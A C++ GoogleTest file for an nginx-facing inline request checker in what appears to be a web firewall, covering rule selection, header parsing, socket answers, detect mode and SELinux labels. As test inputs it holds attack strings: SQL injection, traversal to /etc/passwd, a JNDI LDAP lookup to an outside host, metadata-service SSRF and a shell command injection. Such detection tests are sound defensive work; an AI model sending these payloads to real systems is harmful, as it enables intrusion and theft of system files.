// SPDX-License-Identifier: MIT
// nginx's question before it passes a request on (inline_check.h).
#include <gtest/gtest.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <unistd.h>

#include <algorithm>
#include <atomic>
#include <cstring>
#include <string>

#include "blocklist.h"
#include "inline_check.h"
#include "playbook_runner.h"
#include "rule_engine.h"
#include "test_support.h"

namespace {
const RuleEngine& shipped_rules() {
    static RuleEngine rules("config/rules.yaml");
    return rules;
}
const inlinecheck::Rules& shipped_inline_rules() {
    static PlaybookRunner runner{"config/playbooks.yaml", "config/known_ips.txt", "config/blocklist.txt",
                                 nullptr, nullptr, nullptr, nullptr, nullptr};
    static inlinecheck::Rules r = inlinecheck::rules_for(shipped_rules(), runner.playbooks());
    return r;
}
const HttpClassifier& classifier() {
    static HttpClassifier c(shipped_rules());
    return c;
}
bool denied(const std::string& target, const std::string& ua = "Mozilla/5.0") {
    return inlinecheck::judge(shipped_inline_rules(), classifier(), "GET", target, ua, "").deny;
}
}  // namespace

TEST(InlineCheck, RulesOneRequestCanTriggerThatBlock) {
    std::vector<std::string> names;
    for (const auto& r : shipped_inline_rules().rules) names.push_back(r.name);
    for (const char* want : {"HTTP_SQLI", "HTTP_XSS", "HTTP_TRAVERSAL", "HTTP_JNDI", "HTTP_SHELLSHOCK",
                             "HTTP_METADATA_SSRF", "HTTP_CMD_INJECTION"}) {
        EXPECT_NE(std::find(names.begin(), names.end(), want), names.end()) << want;
    }
    // Counted over many requests, or alert only: never from one request.
    for (const char* not_want : {"HTTP_RECON", "HTTP_FLOOD", "HTTP_ANOMALY"}) {
        EXPECT_EQ(std::find(names.begin(), names.end(), not_want), names.end()) << not_want;
    }
}

TEST(InlineCheck, AttacksAreRefusedOrdinaryRequestsPass) {
    EXPECT_TRUE(denied("/item?id=1%27%20OR%20%271%27=%271"));
    EXPECT_TRUE(denied("/download?file=../../../../etc/passwd"));
    EXPECT_TRUE(denied("/", "${jndi:ldap://203.0.113.9/a}"));
    EXPECT_TRUE(denied("/fetch?url=http://169.254.169.254/latest/meta-data/"));
    EXPECT_TRUE(denied("/ping?host=127.0.0.1;cat%20/etc/passwd"));
    EXPECT_FALSE(denied("/"));
    EXPECT_FALSE(denied("/blog/2026/12/how-we-scaled?utm_source=newsletter"));
    // A search box: people type SQL as text, which alone is not enough.
    EXPECT_FALSE(denied("/search?q=select+the+best+plan+from+our+union+offers"));
    EXPECT_FALSE(denied("/static/app.js?v=3"));
}

TEST(InlineCheck, ParsesNginxsQuestion) {
    inlinecheck::Question q;
    bool keep = false;
    ASSERT_TRUE(inlinecheck::parse_question("GET / HTTP/1.0\r\nHost: localhost\r\nX-Original-URI: /a?b=1\r\n"
                                            "X-Original-Method: POST\r\nX-Real-IP: 203.0.113.5\r\n"
                                            "User-Agent:  curl/8.0 \r\nReferer: http://x/\r\n",
                                            q, keep));
    EXPECT_FALSE(keep);
    EXPECT_TRUE(q.has_target);
    EXPECT_EQ(q.target, "/a?b=1");
    EXPECT_EQ(q.method, "POST");
    EXPECT_EQ(q.client, "203.0.113.5");
    EXPECT_EQ(q.user_agent, "curl/8.0");
    EXPECT_EQ(q.referer, "http://x/");
    inlinecheck::Question q2;
    ASSERT_TRUE(inlinecheck::parse_question("GET / HTTP/1.1\r\nhost: x\r\n", q2, keep));
    EXPECT_TRUE(keep);
    EXPECT_FALSE(q2.has_target);
    ASSERT_TRUE(inlinecheck::parse_question("GET / HTTP/1.1\r\nConnection: close\r\n", q2, keep));
    EXPECT_FALSE(keep);
    EXPECT_FALSE(inlinecheck::parse_question("garbage", q2, keep));
}

TEST(InlineCheck, DefaultPathFollowsTheControlSocket) {
    EXPECT_EQ(inlinecheck::default_path("/run/xdp_engine.sock"), "/run/xdp_engine-inline.sock");
    EXPECT_EQ(inlinecheck::default_path("/tmp/demo"), "/tmp/demo-inline.sock");
}

// Over the socket, as nginx asks: one question per connection (HTTP/1.0)
// and several on one (HTTP/1.1); detect mode refuses nothing.
TEST(InlineCheck, AnswersOverTheSocket) {
    const std::string path = tmp_path("inline_") + std::to_string(getpid()) + ".sock";
    std::string err;
    const int lfd = inlinecheck::open_socket(path, err);
    ASSERT_GE(lfd, 0) << err;
    BlockList blocks(-1, -1, -1, -1, {"192.0.2.0/24"});
    std::atomic<bool> enforce{true};
    auto classifier_ptr = std::make_shared<const HttpClassifier>(shipped_rules());
    inlinecheck::Server server(lfd, std::make_shared<const inlinecheck::Rules>(shipped_inline_rules()),
                               [&] { return classifier_ptr; }, blocks, enforce);

    auto ask = [&](const std::string& requests) {
        const int fd = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
        sockaddr_un a{};
        a.sun_family = AF_UNIX;
        std::strncpy(a.sun_path, path.c_str(), sizeof a.sun_path - 1);
        if (connect(fd, reinterpret_cast<sockaddr*>(&a), sizeof a) != 0) return std::string("connect failed");
        send(fd, requests.data(), requests.size(), 0);
        shutdown(fd, SHUT_WR);
        std::string out;
        char buf[512];
        ssize_t n;
        while ((n = recv(fd, buf, sizeof buf, 0)) > 0) out.append(buf, static_cast<std::size_t>(n));
        close(fd);
        return out;
    };
    auto q = [](const std::string& version, const std::string& uri, const std::string& ip) {
        return "GET / " + version + "\r\nX-Original-URI: " + uri + "\r\nX-Real-IP: " + ip + "\r\n\r\n";
    };
    const std::string sqli = "/item?id=1'+OR+'1'='1";
    EXPECT_EQ(ask(q("HTTP/1.0", sqli, "203.0.113.7")).rfind("HTTP/1.1 403", 0), 0u);
    EXPECT_EQ(ask(q("HTTP/1.0", "/index.html", "203.0.113.7")).rfind("HTTP/1.1 204", 0), 0u);
    // Allow-listed clients pass, whatever they send.
    EXPECT_EQ(ask(q("HTTP/1.0", sqli, "192.0.2.9")).rfind("HTTP/1.1 204", 0), 0u);
    // Keep-alive: three answers on one connection, in order.
    const std::string three = ask(q("HTTP/1.1", "/a", "203.0.113.8") + q("HTTP/1.1", sqli, "203.0.113.8") +
                                  q("HTTP/1.1", "/b", "203.0.113.8"));
    const auto first = three.find("HTTP/1.1 204"), second = three.find("HTTP/1.1 403"),
               third = three.find("HTTP/1.1 204", first + 1);
    EXPECT_NE(first, std::string::npos);
    EXPECT_NE(second, std::string::npos);
    EXPECT_NE(third, std::string::npos);
    EXPECT_TRUE(first < second && second < third) << three;

    enforce = false;
    EXPECT_EQ(ask(q("HTTP/1.0", sqli, "203.0.113.9")).rfind("HTTP/1.1 204", 0), 0u);
    EXPECT_EQ(server.would_deny(), 1u);
    // Let through in detect mode, a request is asked about again after an
    // internal redirect (/ to /index.html): counted once, by its id.
    const std::string again = "GET / HTTP/1.0\r\nX-Original-URI: " + sqli +
                              "\r\nX-Real-IP: 203.0.113.10\r\nX-Request-Id: 5f1d0c0e\r\n\r\n";
    EXPECT_EQ(ask(again).rfind("HTTP/1.1 204", 0), 0u);
    EXPECT_EQ(ask(again).rfind("HTTP/1.1 204", 0), 0u);
    EXPECT_EQ(server.would_deny(), 2u);
    EXPECT_EQ(server.denied(), 2u);
    EXPECT_GE(server.allowed(), 4u);
    unlink(path.c_str());
}

TEST(InlineCheck, SELinuxContextWithAnotherType) {
    EXPECT_EQ(inlinecheck::context_with_type("system_u:object_r:var_run_t:s0", "httpd_var_run_t"),
              "system_u:object_r:httpd_var_run_t:s0");
    EXPECT_EQ(inlinecheck::context_with_type(std::string("system_u:object_r:var_run_t:s0-s0:c0.c1023") + '\0',
                                             "httpd_var_run_t"),
              "system_u:object_r:httpd_var_run_t:s0-s0:c0.c1023");
    EXPECT_EQ(inlinecheck::context_with_type("unlabeled", "httpd_var_run_t"), "");
}
